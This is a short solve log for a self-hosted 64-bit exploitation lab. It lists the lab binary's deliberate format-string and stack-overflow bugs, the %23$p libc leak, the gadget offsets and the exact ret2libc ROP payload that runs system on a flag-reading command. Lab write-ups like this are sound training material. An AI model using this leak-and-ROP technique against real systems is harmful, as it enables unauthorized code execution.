# Synthetic ASLR leak + ret2libc lab — solve evidence (authorized self-hosted)

- Type: **synthetic self-hosted 64-bit pwn lab** on authorized remote lab (ASLR=2, binary non-PIE, no canary, NX enabled, Partial RELRO).
- Binary: `~/ctf-lab/challenges/aslr-lab/aslr_lab` compiled from `scripts/aslr_lab.c`:
  - `fgets(buf, 0x80, stdin); printf(buf);` — format string leak.
  - `read(0, buf, 0x100);` — stack overflow into `buf[0x80]` (saved return at offset 0x88).
  - global `CMD = "cat ~/ctf-lab/challenges/aslr-lab/flag.txt"`.

## Leak stage

- Sending `%23$p` leaks a libc return address; repeated runs show `leaked - libc_base == 0x2a1ca` consistently (libc base derived from `/proc/<pid>/maps` during diagnostic runs; final exploit uses only the leak).
- GOT/PLT not needed; `libc` symbols resolved from `/lib/x86_64-linux-gnu/libc.so.6`: `system` offset `0x58750`; libc `pop rdi; ret` and `ret` gadgets located via pwntools `ROP`.

## Overflow stage

- `scripts/exploit_aslr_lab.py` sends `b"A"*0x88 + p64(ret) + p64(pop_rdi) + p64(CMD) + p64(system)`.
- First run failed with pwntools `ROP(libc)` packing error because `context.arch` was not set to `amd64` (default 32-bit word size); fixed by setting `context.arch = "amd64"`.
- Successful run: `leak=0x75f90e02a1ca`, `libc_base=0x75f90e000000`; `flag_sha256=905a54590d76e22be040fb0592e50a0d5c968bf7e49f06a65b027717663999cc`; `matches_expected=True`.

## Notes

- Plaintext flag stays in remote lab only; repo stores SHA-256; self-check only; no independent verifier. Synthetic lab not counted in real challenge metrics.
